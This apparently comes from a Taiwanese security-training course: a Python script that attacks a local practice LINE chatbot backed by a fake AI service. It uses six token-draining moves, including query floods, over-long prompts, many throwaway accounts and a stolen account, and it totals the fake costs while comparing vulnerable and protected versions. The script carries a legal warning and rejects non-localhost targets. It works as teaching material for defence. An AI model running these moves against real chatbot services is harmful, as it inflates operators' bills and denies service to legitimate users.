"""【法律提醒】未經授權入侵或干擾別人的電腦系統，在台灣觸犯刑法第 36 章「妨害電腦使用罪」。
這裡的攻擊只能打自己電腦上的練習目標；就算是公司自己的系統，也要先取得書面授權、約定範圍和時間。

洗劫 token 的攻擊腳本：用六招讓 LINE 官方帳號的 AI 帳單暴增，算攻擊一共花掉多少錢。同一支腳本打漏洞版和防護版。
花費是從練習目標回的「練習用紀錄」讀的（假 AI 試算的金額，不是真的錢）。
用法（只能打本機，其他位址會拒絕執行）：
    uv run python -m app.units.u04_token_drain.attack --target http://127.0.0.1:8041
"""
import argparse
import sys
from dataclasses import dataclass

from app.legal import LEGAL_NOTICE
from app.safety.localhost import Unreachable, UnsafeTarget, check_target, safe_client

NORMAL = "居家服務一個月最多幾小時？"
WRITE_LONG = "請把長照練習法（假）每一條都詳細解釋，寫一萬字"
TRUNCATED = "（回答已截斷）"  # 系統截斷回答時加的字（攻擊者看得到回答，所以知道被截斷了）
STOLEN = "U-FAKE-FAMILY-A"  # 被盜的家屬帳號（假的）
OTHER_FAMILY = "U-FAKE-FAMILY-B"  # 另一位家屬：用來確認攻擊之後，家屬還能不能問
FLOOD = 6  # 大量查詢：同一個帳號連續問 6 次（防護版一分鐘最多 5 次）
TOO_LONG = 501  # 超長問題：501 個字（防護版最長 500 字）
UNBOUND_ACCOUNTS = 10  # 很多沒綁定帳號：開 10 個帳號
MAX_TRIES = 10  # 被盜的家屬帳號最多問 10 次
UNBOUND_CAP = 20_000  # 以下金額單位都是微美元：沒綁定帳號共用 0.02 美元
ACCOUNT_CAP = 20_000  # 每個已綁定帳號 0.02 美元
DAILY = 100_000  # 每日預算 0.10 美元


@dataclass
class Tally:
    spent: int = 0  # 攻擊到目前一共花掉的錢（微美元）


def usd(micro: int) -> str:
    return f"{micro / 1_000_000:.6f}"


def send(client, tally: Tally, user: str, text: str = "", kind: str = "文字") -> dict:
    reply = client.post("/line", json={"使用者": user, "類型": kind, "文字": text}).json()
    tally.spent += round(reply["練習用紀錄"]["花費"] * 1_000_000)
    return reply


def blocked(reply: dict) -> bool:
    return reply["練習用紀錄"]["呼叫AI"] == 0


def cost(reply: dict) -> int:
    return round(reply["練習用紀錄"]["花費"] * 1_000_000)


def family_still_works(client, tally: Tally) -> bool:
    return not blocked(send(client, tally, OTHER_FAMILY, NORMAL))


def try_media(client, tally: Tally) -> str:
    reply = send(client, tally, "U-FAKE-STRANGER-90", kind="圖片")
    if blocked(reply):
        return "🛡️ 貼圖片：被擋下，沒有送給 AI"
    return f"💥 貼圖片：送給 AI 了（花了 {usd(cost(reply))} 美元）"


def try_flood(client, tally: Tally) -> str:
    replies = [send(client, tally, "U-FAKE-STRANGER-91", NORMAL) for _ in range(FLOOD)]
    first = next((no for no, reply in enumerate(replies, 1) if blocked(reply)), None)
    if first:
        return f"🛡️ 大量查詢：第 {first} 次起被擋下（{replies[first - 1]['回答']}）"
    return f"💥 大量查詢：{FLOOD} 次都送給 AI 了"


def try_long_question(client, tally: Tally) -> str:
    reply = send(client, tally, "U-FAKE-STRANGER-92", NORMAL + "。" * (TOO_LONG - len(NORMAL)))
    if blocked(reply):
        return "🛡️ 超長問題：被擋下，沒有送給 AI"
    return f"💥 超長問題：{TOO_LONG} 字照樣送給 AI 了"


def try_long_answer(client, tally: Tally) -> str:
    answer = send(client, tally, "U-FAKE-STRANGER-93", WRITE_LONG)["回答"]
    if answer.endswith(TRUNCATED):
        return f"🛡️ 要求超長回答：截斷在 {len(answer) - len(TRUNCATED)} token"
    return f"💥 要求超長回答：AI 寫了 {len(answer)} 個字"


def burn_unbound(client, accounts: int, tally: Tally | None = None) -> list[dict]:
    """開很多沒綁定的帳號，每個帳號要求寫一萬字的回答。"""
    tally = tally or Tally()
    return [send(client, tally, f"U-FAKE-STRANGER-{no:02d}", WRITE_LONG) for no in range(1, accounts + 1)]


def try_unbound(client, tally: Tally) -> str:
    spent = sum(cost(reply) for reply in burn_unbound(client, UNBOUND_ACCOUNTS, tally))
    works = family_still_works(client, tally)
    if spent <= UNBOUND_CAP and works:
        return "🛡️ 很多沒綁定帳號：花費停在 0.02 美元以內，已綁定的家屬照常能問"
    return f"💥 很多沒綁定帳號：花了 {usd(spent)} 美元" + ("" if works else "，已綁定的家屬也問不了")


def try_stolen(client, tally: Tally) -> str:
    """被盜的家屬帳號：每次都問剛好 500 字、要求寫一萬字（每一次都花到最多），問到被擋下為止。"""
    question = WRITE_LONG + "。" * (TOO_LONG - 1 - len(WRITE_LONG))
    spent = 0
    for _ in range(MAX_TRIES):
        reply = send(client, tally, STOLEN, question)
        if blocked(reply):
            break
        spent += cost(reply)
    works = family_still_works(client, tally)
    if spent <= ACCOUNT_CAP and works:
        return "🛡️ 被盜的家屬帳號：花費停在 0.02 美元以內，其他家屬照常能問"
    return f"💥 被盜的家屬帳號：花了 {usd(spent)} 美元" + ("" if works else "，其他家屬也問不了")


MOVES = (try_media, try_flood, try_long_question, try_long_answer, try_unbound, try_stolen)


def total(spent: int) -> str:
    mark = "🛡️" if spent <= DAILY else "💥"
    return f"{mark} 攻擊一共花掉 {usd(spent)} 美元，每日預算 0.10 美元"


def report(client) -> list[str]:
    tally = Tally()
    lines = [move(client, tally) for move in MOVES]
    return [*lines, total(tally.spent)]


def main(argv: list[str] | None = None, out=print) -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)  # 練習目標的網址，例如 http://127.0.0.1:8041
    args = ap.parse_args(argv)
    out(LEGAL_NOTICE)
    try:
        check_target(args.target)
    except UnsafeTarget as e:
        out(f"拒絕執行：{e}")
        return 2
    try:
        with safe_client(args.target) as client:
            for line in report(client):
                out(line)
    except Unreachable:
        out(f"連不上練習目標 {args.target}：請先啟動本機練習環境（docker compose up -d）")
        return 3
    return 0


if __name__ == "__main__":
    sys.stdout.reconfigure(encoding="utf-8")  # Windows 的命令列預設不是 UTF-8
    sys.exit(main())
